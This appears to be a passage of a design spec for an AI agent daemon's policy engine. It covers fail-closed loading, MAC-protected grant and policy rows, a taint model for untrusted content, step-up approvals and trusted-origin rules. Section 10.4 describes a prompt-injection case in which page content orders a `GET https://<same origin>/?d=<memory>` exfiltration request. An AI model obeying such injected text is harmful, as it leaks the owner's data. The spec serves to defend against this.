The CLI and API surface is owned by spec 09; the commands that rely on this crate are listed in §9.4.

### 9.3 Fail closed

- At boot, if `policy.toml` or a raw file fails to compile or validate, the engine stays `Unavailable`: every
  evaluation is `Deny(PolicyUnavailable)`, the console and `daromadar doctor` show the load error, and runs that call
  tools park on the deny results normally. The daemon does NOT fall back to the last stored version, because the owner
  may have edited the file to tighten it.
- A failed hot reload leaves the previous snapshot active and reports the error; nothing is half-applied.
- A schema parse failure (a build defect) makes `PolicyEngine::new` fail and the daemon refuses to start.
- A sealed vault never loosens a load error: if the files fail to compile, the engine is `Unavailable` whether or not
  the vault is sealed. The built-in fallback of §9.5 applies only to files that compile, and runs proceed on it only
  when the files compile to the built-in's hash; otherwise the sealed hold parks runs until unseal (§9.5).

### 9.4 Commands and endpoints that use this crate (syntax owned by spec 09)

| command (spec 09 §9.3.3) | what it calls here |
|---|---|
| `daromadar policy check --file <path>` (offline) | `compile` + `load`, no activation; prints load errors, warnings (e.g. `BinariesNeverMatch`, `PathsNotExclusive`, `TRUST_SHARED_HOST`) or the hash |
| `daromadar policy check <tool> --args …` | `evaluate` against the active snapshot with a synthetic run; prints the full `Evaluation` |
| `daromadar policy show --compiled` | prints the active `cedar_text` |
| `daromadar policy reload [--dry-run] [--yes]` (also `config reload` and SIGHUP) | §9.2; refused with `VaultSealed` while sealed (§9.5); from `m4-policy` (until then SIGHUP follows spec 09 §10's interim row) |
| `daromadar policy explain <call_id>` | loads the stored `Evaluation` of that call and the `StoredPolicyVersion` of its hash; prints the determining rules' text |
| `daromadar policy suggest` | `friction::suggestions` (§15) |
| `daromadar grants list` / `daromadar grants revoke <id>` | `GrantStore::list` / `GrantStore::revoke` (§11.5) |
| `daromadar ask --trust <origin>` (repeatable) | owner-named origins of the trusted host set, class 1 (§10.4) |
| run resume after a tripped breaker or unknown-usage limit | `BudgetStore::reset_error_breaker` (§12.6) and the unknown-usage reset (§12.4) |

### 9.5 Control-row MACs and the sealed vault

Authority-bearing control rows carry a MAC, verified before use, so that a database writer (spec 14 ADV-04a, R-07)
cannot forge authority by inserting rows. This spec owns the MAC inputs and the use rules for `daromadar.grants` and
`daromadar.policy_versions`; approval decisions, schedules and skill enablement follow the same rule in specs 12 and
13.

Key: `K_ctl = Vault::derive_subkey(HostKeyLabel::parse("daromadar.control-mac/v1"))` (spec 04), derived by
`daromadar-daemon` at unseal and zeroized at seal. Stores receive it through one trait (module home requested from
spec 00 §15; the HMAC is computed in the daemon's implementation):

```rust
// daromadar_types::control_mac
pub enum ControlTable { Grants, PolicyVersions, Approvals, Schedules, Skills }  // names: "grants", "policy_versions", …
pub enum MacStatus { Valid, Invalid, Missing, KeyUnavailable }
pub trait ControlMacKey: Send + Sync {
    /// HMAC-SHA256(K_ctl, canon encoding with domain "daromadar.control-mac.v1": 1 Str table name, 2 Digest row_digest).
    /// None while the vault is sealed.
    fn mac(&self, table: ControlTable, row_digest: &[u8; 32]) -> Option<[u8; 32]>;
    /// Constant-time comparison. KeyUnavailable while sealed (checked first); Missing when `mac` is None.
    fn verify(&self, table: ControlTable, row_digest: &[u8; 32], mac: Option<&[u8; 32]>) -> MacStatus;
}
```

`ControlMacKey` is the one control-MAC port in `daromadar_types::control_mac` (spec 13 §6.10 names it for all five
tables): grants and policy versions are MAC'd through it here, and approval decisions, schedules and skills through
it in spec 12 (`ControlTable::Approvals`, `Schedules`, `Skills`, row digests per spec 13 §6.10). A second trait over
raw canon bytes in the same module would let the table binding differ per caller.

| table | row digest (recomputed from the row's columns on every read) | not covered (mutable) |
|---|---|---|
| `grants` | `grant_digest` (§11.6); the stored `grant_digest` column must also equal the recomputed value | `uses_remaining`, `consumed_by_call_id`, `last_used_at_ms`, `revoked_at_ms`, `revoked_by_actor_id`, `revoke_reason` |
| `policy_versions` | `version_digest` = `canon::digest`, domain `daromadar.policy-version.v1`: 1 `Uuid` `policy_version_id`, 2 `U32` `version_no`, 3 `Digest` `policy_hash`, 4 `Digest` SHA-256(`source_toml`), 5 `Digest` SHA-256 of the canon `Json` encoding of `cedar_files`, 6 `Digest` SHA-256(`cedar_text`), 7 `Uuid` `loaded_by_actor_id`, 8 `I64` `created_at_ms` | `active`, `activated_at_ms`, `deactivated_at_ms` |

Use rules:

| situation | grants | policy |
|---|---|---|
| vault unsealed | `insert` writes `control_mac`; `candidates()` returns only rows with `MacStatus::Valid` | `record_and_activate` writes `control_mac` |
| vault sealed | `insert` fails with `StoreError::KeyUnavailable` (spec 12/13: an approval cannot be decided while sealed); `candidates()` returns no grants, so every obligation stays and the call is `Ask` (fallback, never Allow); `revoke` still works (it only removes authority) | the active snapshot is the last version activated (and MAC-written) in this boot; if none, `builtin_balanced(extra_blocked_cidrs)` (§8.2) is activated and recorded with `builtin = true`, `control_mac` NULL, `source = startup`; the daemon has already compiled `policy.toml` + `cedar_files` (§9.3; a compile error → `Unavailable`). If the compiled file bundle's `PolicyHash` (§8.4) differs from the built-in bundle's, the engine sets the sealed hold (`PolicyEngine::sealed_hold() -> bool`). The built-in is never allowed to stand in for a different owner file, because it could be looser (owner forbid/ask rules, `blocked_domains`, `[budgets]`, a trimmed `[trust].origins`). While the hold is set, spec 12 starts no turn (the run parks `waiting_unseal`, `unseal:{n}`) and `evaluate` returns `Deny(PolicyUnavailable)` with detail `sealed_hold`, never Allow. The hold is not recorded and the built-in row stays the recorded active version. `reload` returns `VaultSealed` and records nothing; if the newly compiled bundle's hash differs from the active snapshot's, it also sets the sealed hold (a tightening edit made while sealed is never silently ignored) |
| row MAC `Invalid` or `Missing` (not built-in) | never a candidate; the store reports `StoreError::Corrupt { grant_id }` on its warning channel and records spec 08's `control.mac_invalid` | `policy explain` prints the stored text marked "unverified"; nothing is activated from it (the evaluator never reads stored text, §9.1) |
| unseal | — | if the active snapshot is the built-in one, the daemon reads and compiles the files again and calls `reload(…, source = Startup)`; a compile error makes the engine `Unavailable` (§9.3). Otherwise nothing changes. A successful reload clears the sealed hold; a compile error leaves the engine `Unavailable` |

A NULL-MAC `policy_versions` row is accepted as the built-in bundle only when its `policy_hash` and `cedar_text`
equal those of `builtin_balanced` compiled in this process; `policy explain` labels it "built-in (vault sealed)".

**Before the vault exists (until `m4-vault-wiring`, spec 11 §3.4).** A release build has no vault, so it is sealed for
good: the daemon wires `SealedControlMacKey`, whose `mac` returns `None` and whose `verify` returns `KeyUnavailable`.
`serve` then refuses to start (exit 78, spec 09 §9.2; the message names `policy.toml` and `m4-vault-wiring`) when
`policy.toml` compiles to another `PolicyHash` than the built-in `balanced`, instead of setting the sealed hold and
parking every run on an `unseal:*` wait that nothing could wake (spec 12 D-92). Refusing to start admits nothing,
which is stricter than the hold. With the built-in file it runs sealed as this section describes: grants are absent,
no Allow decision can be made (`approve --once` exits 8), and `balanced` asks for no tool that a release build has.
Dev builds (feature `dev-tools` only) use `DevControlMacKey` over `<data>/dev/control-mac.key` (32 bytes, 0600,
created by `init` step 6 in a dev-tools build, spec 10 §6, and checked at every start like the other secret files,
spec 09 §10 step 2), a type that release builds never contain (`cargo xtask verify --release`, spec 11 §7.4),
so the approval path can be exercised there. `m4-vault-wiring` replaces the refusal by the sealed hold and its
`waiting_unseal` parking. Which key a dev build uses from `m4-vault-wiring` on is an open question of this spec,
settled before that worktree starts.

**Dev data directory (permanent).** A binary built without `dev-tools` refuses to start when `<data>/dev/` exists
(exit 78; spec 11 §3.4 dev build guard, spec 10 §7.3). The rule does not end with `m4-vault-wiring`: dev builds keep
`<data>/dev/effects.log` (spec 11 §3.4) after it.

**Host-root rotation.** `K_ctl` is stable across a plain `rekey` and changes only with `rekey(RekeyOptions {
rotate_host_root: true, .. })` (spec 04 §4.6, §19 item 12). Without a re-sign step every control row would verify
`Invalid` afterwards: permanent grants would stop discharging, every schedule tick and skill run would fail its
`verify:{k}` step, and each row would raise `control.mac_invalid`. The daemon therefore runs every rotation it
performs (the only entry point is spec 09 `VaultService::rekey`: `daromadar vault rekey`, `POST
/api/v1/vault/rekey`; the same path spec 08 §7.2 uses for the checkpoint key) as follows:

1. It always includes `HostKeyLabel::parse("daromadar.control-mac/v1")` in `RekeyOptions.export_previous` (beside
   spec 08's checkpoint label), so `RekeyReport.previous_subkeys` returns the old `K_ctl`.
2. From the start of the rekey until step 4 ends, `ControlMacKey` answers as if sealed (`mac` → `None`, `verify` →
   `KeyUnavailable`), so no row is verified or written against a key that does not match the table: grants count as
   absent (Ask), schedule ticks park `waiting_unseal`, authority-creating writes fail `KeyUnavailable`.
3. For each table in order `grants`, `approvals` (rows with an Allow* decision), `schedules`, `skills` (rows with
   `control_mac` set), `policy_versions` (rows with `control_mac` set; the NULL built-in row is skipped), in ONE
   PostgreSQL transaction per table: recompute each row's digest (this section, spec 13 §6.10) and verify its MAC
   under the previous key; for the rows that verify `Valid`, compute the MAC under the new key and write it with
   spec 13's `ControlStore::remac_rows(table, ids, new_macs)` (the guard trigger allows a `control_mac`-only change
   made by that method and nothing else); append `control.mac_rekeyed { table, rows }` (spec 08 §4.4, scope `sys`;
   rows = number rewritten) in the same transaction. `Invalid` and `Missing` rows are left untouched and stay
   findings (`control.mac_invalid`, once per row per process): a rotation never launders a forged row.
4. Zeroize the previous key and switch `ControlMacKey` to the new `K_ctl`.

The previous key exists only in memory. If the daemon dies after the vault commit and before the last table's
transaction, the rows of the tables not yet rewritten verify `Invalid` under the new key and are reported as
findings; the owner restores that authority by deciding again (grants, approvals), re-creating schedules and
re-approving skills, and a policy version row only loses its "verified" label in `policy explain` (the evaluator
compiles from files, §9.1). A host-root rotation that does not export the old sub-key (the standalone `tijori` CLI,
which knows nothing of daromadar) cannot re-sign anything: spec 04 §18's `tijori rekey --rotate-host-root` prints
that every `derive_subkey` output changes and that host-signed or host-MAC'd data stops verifying, and requires the
typed confirmation `rotate host root` or `--accept-host-key-change` (otherwise exit 2, nothing changed); after a
confirmed rotation every control row of a vault that daromadar uses is `Invalid` and is recovered the same way. Test SEC-POL-06 (spec 14) covers both paths.

Residual risk (spec 14 R-07): the MAC covers only immutable columns, so a database writer can un-revoke a grant or
reset a consumed once-grant. Both changes contradict the audit chain (`grant.revoked`, `grant.consumed`), and a reset
once-grant still matches only its exact `call_digest` and `once_call_id`, and only in that call's §13.4 re-check.

## 10. Taint model

### 10.1 Sources

Taint bits are `daromadar_types::TaintSet` (brief §4); bit values are fixed by spec 00 and never reused. A run's
taint only grows. Bits are added by the dispatcher (brief §6.1 step 8) from the table below. The Cedar `context.taint`
set uses the names in the last column.

| bit (spec 00) | constant | Cedar name |
|---|---|---|
| `1 << 0` | `WEB` | `"web"` |
| `1 << 1` | `BROWSER` | `"browser"` |
| `1 << 2` | `HTTP` | `"http"` |
| `1 << 3` | `UNTRUSTED_MEMORY` | `"untrusted_memory"` |
| `1 << 4` | `FILE_FROM_NETWORK` | `"file_from_network"` |

| tool result | bits added |
|---|---|
| `http_request` (any method, any status, including error bodies and 3xx results) | `HTTP \| WEB` |
| `browser_navigate`, `browser_snapshot`, `browser_screenshot`, `browser_wait_for`, `browser_tabs`, `browser_back`; any `browser_*` Effect tool whose result includes page content | `BROWSER \| WEB` |
| `memory_recall`, `memory_timeline` returning ≥ 1 item with `MemoryTrust::Quarantined` (spec 15 §7.6, the memory owner's rule); `Trusted` and `AgentInferred` items add no taint. Context assembly recalls through `RecallChannel::Instruction` (Trusted only, spec 12 §11 block B3) and adds none | `UNTRUSTED_MEMORY` |
| `workspace_exec`, `workspace_read_file`, `workspace_grep`, `workspace_glob`, `workspace_list_dir` when `SandboxManager::workspace_trust(ws, run)` (spec 06 §12.2) reports untrusted content: the container made an egress connection in this run (`network_touched`), or the mounted project volume carries a non-zero taint record (written by a tainted run or by a container that received network bytes, spec 06 §12.2, SBX-13). A run that mounts such a volume is tainted before its first workspace tool result is released | `FILE_FROM_NETWORK` |
| (proxy) first allowed connection from the run's workspace container, at `before_first_byte` (spec 06 §6.6) | `FILE_FROM_NETWORK` |
| `artifact_read` of an artifact created from a tainted result | the artifact's recorded taint |
| `ask_user` answers, owner messages, schedule instructions written by the owner, skill text | none (owner authority [research: priorart A1f]) |

Derived runs inherit taint (spec 14 INV-10). The run row is created with the inherited values in the same
`ControlStore::create_run` transaction (spec 12, spec 13):

| derived run | `taint` | `tainted_at_ms` | `trusted_origins` |
|---|---|---|---|
| `Followup` run, and a continuation of a conversation (spec 12 `continue_conversation`) | parent's `taint` | run creation time if non-empty | parent's set |
| run fired by a schedule (`Scheduled`, including one-shot `at` schedules) | `schedules.taint_at_create` (the creating run's taint; 0 for owner-created schedules) | run creation time if non-zero | the creating run's set stored with the schedule; owner-created: task URLs only |

`tainted_at_ms` is the derived run's creation time, not the parent's, so only grants created in the derived run after
that moment can discharge its `TaintStepUp` obligations (§11.2 rule 8); run-scoped grants never carry over.
`workspace_origins` (§10.4 class 5) is never inherited: a derived run starts with an empty set. A schedule's
`taint_at_create` and stored trusted set are used only after spec 12 verifies the schedule row's control MAC (§9.5);
while the vault is sealed such a run parks as `waiting_unseal` (resolution B7).

### 10.2 Ordering

The new taint is committed durably on the run row (`taint`, and `tainted_at_ms` if it was empty) BEFORE the tool
result is returned to the model or written into any transcript [consult: codex Q13]. If that commit fails, the result
is not released (the call ends `failed`).

### 10.3 Step-up set

```rust
/// `trust` is the active snapshot's `PolicyConfig.trust` (classes 3 and 3w, §10.4); `destination_trusted` reads it.
pub fn needs_step_up(action: PolicyAction, b: &ResourceBinding, run: &RunPolicyState, trust: &TrustConfig) -> bool {
    if run.taint.is_empty() { return false; }
    use PolicyAction::*;
    match action {
        HttpMutate | WorkspaceExec | BrowserInteract | BrowserSecretFill | ScheduleManage => true,
        #[cfg(feature = "dev-tools")]
        DevEffect => true,
        HttpGet | BrowserRead => b.uses_vault_handle() || (b.opens_destination() && !destination_trusted(b, run, trust)),
        EgressConnect => matches!(b, ResourceBinding::Connection { source: ConnSource::Workspace, .. })
                         && !destination_trusted(b, run, trust),
        _ => false,
    }
}
```

Differences from the brief's list, decided here: `schedule_manage` is in the set (a tainted run must not turn
attacker text into a future owner-authority instruction); a tainted `http_get` that injects a credential steps up
even to a trusted destination; `egress_connect` from the browser container is not stepped up (§14.3; brief §8's
"proxy CONNECT" is read as workspace-container connections, resolution B12); a workspace connection to one of the
run's `workspace_origins` or to a `[trust].origins` entry is not stepped up (§10.4 classes 5 and 3w, resolution
B11), while those registry origins never make a tool-level GET or navigation trusted.

By milestone (spec 11 §3.4): at M2 `needs_step_up` holds the `DevEffect` arm, so a tainted dev-build run's
`dev_effect` call carries `TaintStepUp` exactly as above (test S3), and an `AllowOnce` grant created after
`tainted_at_ms` is the only grant that discharges it (§11.2 rule 8). The other arms name actions that no M2 tool
has; they, the trusted host set (§10.4) and `destination_trusted` arrive with `m4-policy`.

### 10.4 Trusted host set and `destination_trusted`

A run's trusted host set (exact normalised origins) is the union of:

1. origins the owner named for the task: `trusted_origins` given explicitly on `daromadar ask --trust <origin>` /
   the API, plus every `http://` or `https://` URL in the owner's task text (bare domain names are not extracted);
2. origins of the run's skill's declared domains (spec 12; `example.com` → `https://example.com`);
3. `policy.toml [trust].tool_origins`;
4. origins of model-directed requests (`http_request` URLs, `browser_navigate`/`browser_back` targets, workspace
   egress connections) whose own call completed WITHOUT adding taint, while the run was untainted. Concretely: the
   dispatcher (or `before_first_byte` for a connection) commits the call's taint and the origin in ONE transaction,
   and appends the origin to `trusted_origins` only if the run's taint is still empty AFTER that call's taint has been
   applied. An origin whose call or CONNECT set the run's taint is never added: it is the origin whose content can
   carry an injection, and trusting it would let that page order `GET https://<same origin>/?d=<memory>` with no
   step-up (spec 14 SEC-INJ-02). Browser sub-resource connections are never added.

With the v1 taint sources (§10.1) every `http_request` result, every browser read result and every workspace
connection adds taint, so class 4 is empty in practice and the set consists of classes 1–3 (class 3 =
`[trust].tool_origins`, empty by default): the owner-named and skill origins plus any `tool_origins`. Class 4 is
kept for a future tool that contacts an origin without releasing its content to the run; such an origin is trusted
only because none of its bytes reached the run.

Class 5, workspace origins (resolution B11). A separate per-run set `workspace_origins`, consulted ONLY for
`egress_connect` with `source = workspace`: the origin of the workspace connection whose `before_first_byte` commit
found the run's taint empty (spec 13 §10.5 `record_workspace_connection`, atomic with the run and volume
`FILE_FROM_NETWORK`); a second connection authorised while the run was clean but committing after the first is not
recorded (spec 06 §6.6): its own connection proceeds, and a later connection to its host is stepped up. Origins the
run already trusted before that commit stay trusted through classes 1–4. `before_first_byte` (spec 06 §6.6,
implemented in spec 12's `egress_auth`) appends the origin in the same transaction that commits the taint and the
volume record, so the store checks "taint empty" atomically. So a clean run that fetches from a host keeps using that host for further workspace
traffic without a card, and any other new host is stepped up. Class 5 never makes an `http_get`, `browser_read` or
`browser_navigate` destination trusted, so the first-origin injection of spec 14 SEC-INJ-02 stays closed for tool
calls.

Class 3w, registry origins (resolution B11). `policy.toml [trust].origins` is consulted ONLY for `egress_connect`
with `source = workspace`, exactly like class 5. It never makes an `http_get`, `browser_read`, `browser_navigate` or
`browser_back` destination trusted, because these origins host third-party content that can carry an injection
(spec 14 decision 19's rationale applies). Classes 3 and 3w are read from the active `PolicyConfig` at evaluation time and
are never copied into `runs.trusted_origins` or `runs.workspace_origins`.

`destination_trusted` is true when the request opens no new destination (table §4.2), or its destination origin is
in `trusted_origins` (classes 1, 2, 4) or `[trust].tool_origins` (class 3), or, for a `Connection` binding with
`ConnSource::Workspace` only, in `[trust].origins` (class 3w) or `workspace_origins` (class 5).
Both sets are stored on the run (spec 13 `daromadar.runs`: `trusted_origins` and `workspace_origins`, each with an
only-grows trigger) and only grow; nothing is added under class 4 or 5 once taint is non-empty before the call's
(or connection's) commit.
An approved `TaintStepUp` for a destination does not add it to either set; the AllowForRun `Origin` grant (§11.3) is
what lets later calls to it pass.

## 11. Grants

### 11.1 Type

```rust
pub struct Grant {
    pub id: GrantId,
    pub workspace_id: WorkspaceId,
    pub actor_id: ActorId,                 // owner the grant applies to (the run's actor)
    pub scope: GrantScope,
    pub obligation: ObligationKind,        // RuleAsk{rule_id} | TaintStepUp | SoftBudget
    pub action: PolicyAction,
    pub constraint: GrantConstraint,
    pub soft_threshold: Option<u64>,       // SoftBudget only
    pub taint_snapshot: Option<TaintSet>,  // TaintStepUp only: run taint when the grant was made
    pub uses_remaining: Option<u32>,       // Some(1) for AllowOnce (0 once consumed), None otherwise (§11.6)
    pub created_from_approval: ApprovalId,
    pub created_by: ActorId,
    pub created_at_ms: i64,
    pub expires_at_ms: Option<i64>,
    pub revoked_at_ms: Option<i64>,
    pub policy_hash_at_creation: PolicyHash,
}
pub enum GrantScope {
    Once { run_id: RunId, call_id: CallId },   // the call whose approval created it
    Run { run_id: RunId },
    Permanent,
}
pub enum GrantConstraint {
    CallDigest([u8; 32]),                                              // AllowOnce
    Origin { origin: String, methods: Option<BTreeSet<String>>, handle: Option<String> },
    HandleAtOrigin { handle: String, origin: String },
    Binary { name: String },
    Path { path: String },
    PathPrefix { dir: String },                                        // matches dir and everything below
    MemoryScope { scope: String },
    ScheduleOp { op: ScheduleOp },
    AnyResource,                     // actions whose resource is Workspace; for a SoftBudget grant, any action (§11.3)
}
```

Stored in `daromadar.grants` (spec 13 DDL), one row per grant, in the lossless form of §11.6. Grants never become
Cedar text.

### 11.2 Matching

A grant `g` discharges obligation `ob` for evaluation input `inp` iff all hold:

1. `g.workspace_id == req.workspace_id` and `g.actor_id == req.actor_id`;
2. `g.action == req.action` (skipped for `SoftBudget`, §11.3);
3. `g.obligation == ob.kind` (for `RuleAsk`, equal `rule_id`);
4. `g.revoked_at_ms.is_none()` and `g.expires_at_ms.map_or(true, |e| now_ms < e)`;
5. scope: `Run{run_id}` → `run_id == req.run_id`; `Once{run_id, call_id}` → `run_id == req.run_id` AND
   `req.call_id == Some(call_id)` AND `inp.execution_recheck`; `Permanent` → always. A once grant therefore never
   discharges an obligation in an ordinary evaluation, and never for any call other than the one it was approved
   for, even one with an identical `call_digest`;
6. `g.uses_remaining != Some(0)`;
7. constraint matches the binding: `CallDigest(d)` → `req.call_digest == Some(d)`; `Origin` → equal normalised
   origin, method in `methods` when `Some`, equal handle (`None` matches only calls without a handle);
   `HandleAtOrigin` → equal handle and frame origin; an `Origin`/`HandleAtOrigin` constraint with origin `null`
   never matches; `Binary` → equal name; `Path` → equal path; `PathPrefix` →
   path equals `dir` or starts with `dir + "/"`; `MemoryScope` → equal scope; `ScheduleOp` → equal op;
   `AnyResource` → resource type is `Workspace`, except that a `SoftBudget` grant's `AnyResource` matches every
   resource type (rule 2 is likewise skipped for `SoftBudget`, §11.3);
8. `TaintStepUp`: `run.tainted_at_ms.is_some()`, `g.created_at_ms >= run.tainted_at_ms`, and
   `run.taint ⊆ g.taint_snapshot` (a grant made before taint, or before a new kind of taint arrived, does not count);
9. `SoftBudget`: `g.soft_threshold >= ob.soft_threshold`.

Rule-id matching survives policy reloads: a `RuleAsk{rule_id}` grant keeps applying while a rule with that id exists
and is satisfied. Removing the rule makes the grant inert; the grant still requires an exact resource, so editing the
rule's conditions cannot widen what the grant covers.

### 11.3 Decision → grant shape

For each outstanding obligation of the approved call, the decision creates one grant:

| obligation \ decision | AllowOnce | AllowForRun | AlwaysAllowScoped |
|---|---|---|---|
| `RuleAsk` | `Once{run_id, call_id: approval.call_id}`, `CallDigest`, uses 1 | `Run`, resource constraint (table below) | `Permanent`, resource constraint, `expires_at = now + grants.permanent_ttl` |
| `TaintStepUp` | `Once{run_id, call_id: approval.call_id}`, `CallDigest`, `taint_snapshot` | `Run`, resource constraint, `taint_snapshot` | capped to `Run` (shown on the card) |
| `SoftBudget` | `Once{run_id, call_id: approval.call_id}`, `CallDigest`, threshold | `Run`, `AnyResource`-style match for every action, threshold | capped to `Run` |

A once grant is bound to the approved call by `call_id` as well as by `CallDigest`. Two calls with identical
arguments and binding have the same digest (spec 16 §7.5 computes it without the call id), so the digest alone would
let a sibling call use the grant (§11.2 rule 5).

`SoftBudget` grants use `action` = the call's action but rule 2 of §11.2 is skipped for `SoftBudget` (a budget
approval covers the run, not one action).

Shapes by approval kind (§13.1):

| kind | offered decisions | grants |
|---|---|---|
| `tool` | all four (subject to the "NOT offered" cells below) | per the two tables in this section |
| `egress` | AllowForRun, AlwaysAllowScoped, Deny (AllowOnce is not offered: the connection is gone) | `Origin{origin}` for `egress_connect`, scope `Run` / `Permanent` |
| `budget` | AllowForRun, Deny | one `SoftBudget` grant, scope `Run`, threshold = the crossed threshold, constraint `AnyResource`; Deny ends the run's turn loop (spec 12) |

Resource constraints:

| action | AllowForRun | AlwaysAllowScoped |
|---|---|---|
| `http_get`, `http_mutate` | `Origin{origin, methods: None, handle}` | `Origin{origin, methods: Some({method}), handle}` |
| `browser_read`, `browser_interact` | `Origin{frame origin}` (not offered when the origin is `null`, §4.2) | `Origin{frame origin}` (not offered when the origin is `null`, §4.2) |
| `browser_secret_fill` | `HandleAtOrigin` (not offered when the origin is `null`, §4.2) | `HandleAtOrigin` (not offered when the origin is `null`, §4.2) |
| `workspace_exec` | `Binary{name: "sh"}` (covers every command of the run; `Warning::InterpreterBinary`) | NOT offered |
| `workspace_read`, `workspace_write` | `PathPrefix{parent dir}` | `Path{path}` |
| `memory_write`, `memory_read` | `MemoryScope{scope}` | `MemoryScope{scope}` |
| `schedule_manage` | `ScheduleOp{op}` | NOT offered |
| `egress_connect` | `Origin{origin}` | `Origin{origin}` |
| `vault_list`, `interact`, `artifact_read`, `schedule_read` | `AnyResource` | `AnyResource` |
| `dev_effect` (feature `dev-tools`) | `AnyResource` | NOT offered |

Interpreter binaries (`sh`, `bash`, `zsh`, `dash`, `fish`, `env`, `xargs`, `python`, `python3`, `node`, `perl`,
`ruby`, `php`, `lua`, `osascript`): a `Binary` grant would cover arbitrary code, so AlwaysAllowScoped is not offered
and the card shows `Warning::InterpreterBinary` on AllowForRun. Every v1 `workspace_exec` call has binary `sh`
(§4.2), so this rule always applies to it; the card says in plain words that AllowForRun lets the run execute any
command in its container without asking again for this obligation.

`Deny{feedback}` creates no grant. There are no deny-grants in v1; standing denials are `forbid` rules.

### 11.4 Creating grants

```rust
/// The approval as this crate reads it. Spec 13's `ApprovalRecord` lives in `daromadar-runtime`, which this crate
/// cannot depend on (spec 00 row 20, a cycle); the runtime builds this view from the record and the run. Not spec
/// 09's wire `ApprovalView`, which is a console DTO.
pub struct ApprovalView {
    pub approval_id: ApprovalId,
    pub workspace_id: WorkspaceId,
    pub actor_id: ActorId,                     // the run's actor (Grant.actor_id)
    pub run_id: RunId,
    pub kind: ApprovalKind,                    // Tool | Egress | Budget (§13.1)
    pub call_id: Option<CallId>,               // kind Tool only
    pub call_digest: Option<[u8; 32]>,         // kind Tool only
    pub action: PolicyAction,
    pub binding: Option<ResourceBinding>,      // the call's binding when the card was made (kind Tool; Egress: Connection)
    pub egress_origin: Option<String>,         // kind Egress only
    pub budget_threshold: Option<u64>,         // kind Budget only
    pub obligations: Vec<Obligation>,          // approvals.obligations
    pub taint_at_request: TaintSet,            // for TaintStepUp grants' taint_snapshot
    pub policy_hash: PolicyHash,               // of approvals.policy_version_id
    pub state: ApprovalState,
    pub deadline_ms: i64,
}
/// `approvals.state` one to one (spec 13); owned here so that the view needs no runtime type.
pub enum ApprovalState { Pending, Approved, Rejected, Expired, Cancelled }

pub fn grants_for_decision(approval: &ApprovalView, decision: &Decision, by: ActorId, now_ms: i64,
                           cfg: &GrantConfig, ids: &dyn IdGen) -> Result<Vec<Grant>, DecisionError>;

pub enum DecisionError { NotOffered { decision: &'static str }, AlreadyDecided, Expired, DigestMismatch }
```

`grants_for_decision` returns `DecisionError::NotOffered` for `AllowOnce` when `approval.call_id` is `None`.
Egress and budget approvals have no call, and AllowOnce is not offered for them anyway (§11.3).

The grants are inserted in the same transaction that moves the approval from pending to decided (spec 13
`decide_approval`, compare-and-swap on status). That transaction changes only the `approvals` row and inserts the
grants; it never moves the call ledger. The ledger transition of a parked call happens later, when the runtime
settles or executes it (spec 12 §7.4, §7.5) after the re-evaluation of §13.4. The store writes each grant's
`grant_digest` and `control_mac` (§9.5) in that transaction, so no decision that creates a grant can be recorded while
the vault is sealed. AlwaysAllowScoped requires re-authentication in the console only (a console sensitive action,
spec 09 §3.6); CLI and API-token decisions through the local API token need none for any decision (AllowOnce,
AllowForRun, AlwaysAllowScoped, Deny), `daromadar approve --always` included (owner decision D8; spec 14 records the
same-user token reader as an owner-accepted residual risk). The other three decisions need no re-authentication on
any surface; there is no `approval_any` option (`api.reauth_extra` defaults to `[]`, spec 09).

### 11.5 Store, revocation, expiry

```rust
pub struct GrantQuery { pub workspace_id: WorkspaceId, pub actor_id: ActorId, pub run_id: RunId,
                        pub action: PolicyAction, pub now_ms: i64 }

#[async_trait::async_trait]
pub trait GrantStore: Send + Sync {
    /// Computes grant_digest and control_mac (§9.5); KeyUnavailable while the vault is sealed.
    async fn insert(&self, grants: &[Grant]) -> Result<(), StoreError>;
    /// Unrevoked, unexpired grants for (workspace, actor, action) that are Permanent or scoped to run_id,
    /// plus SoftBudget grants of the run for any action — only those whose control MAC verifies (§9.5).
    /// While the vault is sealed: Ok(empty).
    async fn candidates(&self, q: &GrantQuery) -> Result<Vec<Grant>, StoreError>;
    /// Atomically decrements uses_remaining 1 → 0 for every id; fails without change if any is already 0.
    /// Each id must be a once grant whose `call_id` equals `call`; otherwise it fails without change.
    async fn consume_once(&self, ids: &[GrantId], call: CallId, now_ms: i64) -> Result<(), ConsumeError>;
    async fn revoke(&self, id: GrantId, by: ActorId, reason: &str, now_ms: i64) -> Result<bool, StoreError>;
    async fn list(&self, filter: &GrantFilter) -> Result<Vec<Grant>, StoreError>;
}
```

`MemGrantStore` (this crate) and the PostgreSQL implementation (`daromadar-store-pg`) both pass
`daromadar_policy::assert_grant_store_contract!`. Revocation (`daromadar grants revoke <id>`, console) takes effect at
the next evaluation; it does not stop a call already `executing`. Run-scoped grants stop matching when the run
reaches a terminal status (no evaluations happen for terminal runs) and are not deleted. Permanent grants default to
`daromadar.toml [grants] permanent_ttl = "90d"` (`"0"` = no expiry; key owned by this spec) and are listed with
last-used time on the console's grants page. Both stores are constructed with an `Arc<dyn ControlMacKey>` (§9.5);
the contract macro runs every case with an unsealed test key and repeats the MAC cases with a sealed one.

### 11.6 Storage form and `grant_digest`

PostgreSQL stores a grant without loss, so a round trip through `daromadar-store-pg` never widens it. Spec 13's
`daromadar.grants` holds (column names are spec 13's):

| `Grant` field | column | rule |
|---|---|---|
| `constraint` | `resource_constraint jsonb NOT NULL` (+ `call_digest bytea` copy for `call_digest` kinds) | the canonical serialisation below; there is no `resource_kind`/`resource_value` pair |
| `action` | `cedar_action` | `PolicyAction::cedar_name` |
| `taint_snapshot` | `taint_snapshot integer` | NOT NULL iff `obligation_kind = 'taint_step_up'`; `TaintSet` bits (§10.1) |
| `soft_threshold` | `soft_threshold bigint` | NOT NULL iff `obligation_kind = 'soft_budget'` |
| `uses_remaining` | `uses_remaining integer` (`1`, `0` or NULL), `consumed_by_call_id` | `Some(1)` only for scope `once`; `consume_once` is `SET uses_remaining = 0, consumed_by_call_id = $call WHERE uses_remaining = 1 AND once_call_id = $call` |
| `scope` | `scope`, `run_id`, `once_call_id` | `once`/`run` carry `run_id`; `once_call_id` NOT NULL iff scope `once`; `permanent` has neither |
| `created_by` / `created_from_approval` | `granted_by_actor_id` / `source_approval_id` | immutable after insert (covered by `grant_digest`) |
| — | `grant_digest bytea`, `control_mac bytea` | §9.5; both written at insert, checked on every `candidates()` read |

`GrantConstraint` serde form (`#[serde(tag = "kind", rename_all = "snake_case", deny_unknown_fields)]`), a closed
set of kinds:

| kind | fields | example |
|---|---|---|
| `call_digest` | `digest` (64 lowercase hex) | `{"kind":"call_digest","digest":"9f…"}` |
